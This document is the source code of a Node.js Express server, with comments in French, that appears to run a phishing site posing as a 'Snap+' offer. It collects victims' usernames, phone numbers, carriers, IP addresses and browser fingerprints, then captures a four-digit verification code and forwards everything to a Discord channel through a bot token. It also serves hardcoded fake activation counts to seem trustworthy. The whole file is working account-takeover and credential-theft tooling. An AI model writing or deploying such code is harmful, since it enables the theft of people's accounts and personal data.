const express = require('express');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

// ?? � d�finir dans les variables d'environnement Render
const DISCORD_BOT_TOKEN = process.env.DISCORD_BOT_TOKEN || '';
const DISCORD_CHANNEL_ID = process.env.DISCORD_CHANNEL_ID || '1586088327126454364';
const DISCORD_API = 'https://discord.com/api/v10';

app.use(express.json());
app.use(express.static(__dirname));

const sessions = new Map();

async function sendDiscord(content) {
  if (!DISCORD_BOT_TOKEN || !DISCORD_CHANNEL_ID) {
    console.log('[Discord] config manquante:', content);
    return;
  }
  try {
    const res = await fetch(`${DISCORD_API}/channels/${DISCORD_CHANNEL_ID}/messages`, {
      method: 'POST',
      headers: {
        'Authorization': `Bot ${DISCORD_BOT_TOKEN}`,
        'Content-Type': 'application/json'
      },
      body: JSON.stringify({ content })
    });
    if (!res.ok) {
      const txt = await res.text();
      console.error('[Discord] HTTP', res.status, txt);
    }
  } catch (e) {
    console.error('[Discord] erreur:', e.message);
  }
}

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'index.html'));
});

app.get('/api/live', (req, res) => {
  res.json({ ok: true, users: 1052, activations: 458 });
});

app.post('/api/submit', async (req, res) => {
  const { country, operator, phone, username, clientIp, fp } = req.body || {};
  const id = 'sess-' + Date.now() + '-' + Math.random().toString(36).slice(2, 8);

  sessions.set(id, {
    state: 'awaiting_code',
    username: username || '',
    code: null,
    createdAt: Date.now()
  });

  const lines = [
    '**?? Nouvelle demande Snap+**',
    `?? Session : \`${id}\``,
    `?? Pseudo : **${username || '?'}**`,
    `?? Num�ro : **${phone || '?'}**${country ? ` (${country})` : ''}`,
    `?? Op�rateur : **${operator || '?'}**`,
    clientIp ? `?? IP : \`${clientIp}\`` : null,
    fp && fp.browser ? `?? Navigateur : ${fp.browser}` : null
  ].filter(Boolean).join('\n');

  await sendDiscord(lines);
  res.json({ ok: true, id });
});

app.post('/api/code', async (req, res) => {
  const { id, code } = req.body || {};
  const sess = sessions.get(id);
  if (!sess) return res.json({ ok: false, error: 'session' });
  if (!/^\d{4}$/.test(String(code || ''))) return res.json({ ok: false, error: 'invalid' });

  sess.code = code;

  const lines = [
    '**?? Code re�u**',
    `?? Session : \`${id}\``,
    `?? Pseudo : **${sess.username || '?'}**`,
    `? Code : **${code}**`
  ].join('\n');

  await sendDiscord(lines);
  sess.state = 'done';
  res.json({ ok: true });
});

app.get('/api/state/:id', (req, res) => {
  const sess = sessions.get(req.params.id);
  if (!sess) return res.json({ ok: false, error: 'session' });
  res.json({ ok: true, state: sess.state, username: sess.username });
});

app.get('/health', (req, res) => {
  res.json({ status: 'ok' });
});

app.listen(PORT, () => {
  console.log(`Server listening on port ${PORT}`);
});
